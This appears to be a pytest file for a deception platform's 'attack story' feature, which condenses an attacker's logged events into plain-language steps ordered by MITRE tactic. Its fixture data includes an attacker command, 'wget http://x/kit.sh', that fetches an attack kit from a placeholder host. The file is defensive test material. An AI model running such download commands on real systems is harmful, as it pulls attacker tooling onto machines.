"""The short attack story at the top of an attacker's page."""

from datetime import datetime, timedelta, timezone

from api.story import attack_story

T0 = datetime(2026, 1, 1, tzinfo=timezone.utc)


def ev(i, action_type, tactic, **kw):
    return {"action_type": action_type, "mitre_tactic": tactic, "timestamp": T0 + timedelta(seconds=i),
            "protocol": kw.pop("protocol", "ssh"), "session_id": f"s{i}", "host": kw.pop("host", None),
            "command": kw.pop("command", ""), "username": kw.pop("username", ""), **kw}


def test_story_orders_first_tactic_occurrences():
    timeline = [
        ev(0, "login_success", "Initial Access", protocol="ftp", username="j.harper", breadcrumb="ftp-onboarding"),
        ev(1, "command", "Discovery", command="uname -a", host="web-prod-01"),
        ev(2, "command", "Discovery", command="id"),  # same tactic again: not a new step
        ev(3, "lateral_movement", "Lateral Movement", to_host="jenkins-01", success="true"),
        ev(4, "command", None, command="ls"),  # no tactic: not a step
    ]
    steps = attack_story(timeline)
    assert [s["tactic"] for s in steps] == ["Initial Access", "Discovery", "Lateral Movement"]
    assert steps[0]["title"] == "Logged in to FTP" and "ftp-onboarding" in steps[0]["detail"]
    assert steps[1]["detail"] == "uname -a" and steps[1]["host"] == "web-prod-01"
    assert steps[2]["title"] == "Moved to jenkins-01"
    assert steps[0]["session_id"] == "s0" and steps[0]["time"] == T0


def test_story_limits_steps():
    tactics = ["Initial Access", "Execution", "Persistence", "Privilege Escalation", "Defense Evasion",
               "Credential Access", "Discovery", "Lateral Movement", "Collection", "Command and Control"]
    steps = attack_story([ev(i, "command", t, command=f"c{i}") for i, t in enumerate(tactics)])
    assert len(steps) == 8 and steps[-1]["tactic"] == "Lateral Movement"


def test_story_empty():
    assert attack_story([]) == []


def test_failed_lateral_move_is_worded_as_an_attempt():
    steps = attack_story([ev(0, "lateral_movement", "Lateral Movement", to_host="db-prod-01", success="false")])
    assert steps[0]["title"] == "Tried to reach db-prod-01"


def test_steps_read_as_plain_language():
    steps = attack_story([
        ev(0, "login_failure", "Credential Access", protocol="rdp"),
        ev(1, "command", "Discovery", command="uname -a"),
        ev(2, "command", "Persistence", command="crontab -l"),
        ev(3, "command", "Command and Control", command="wget http://x/kit.sh"),
    ])
    assert [s["title"] for s in steps] == [
        "Guessed passwords on RDP", "Looked around the system", "Set up persistence", "Downloaded attack tools"]
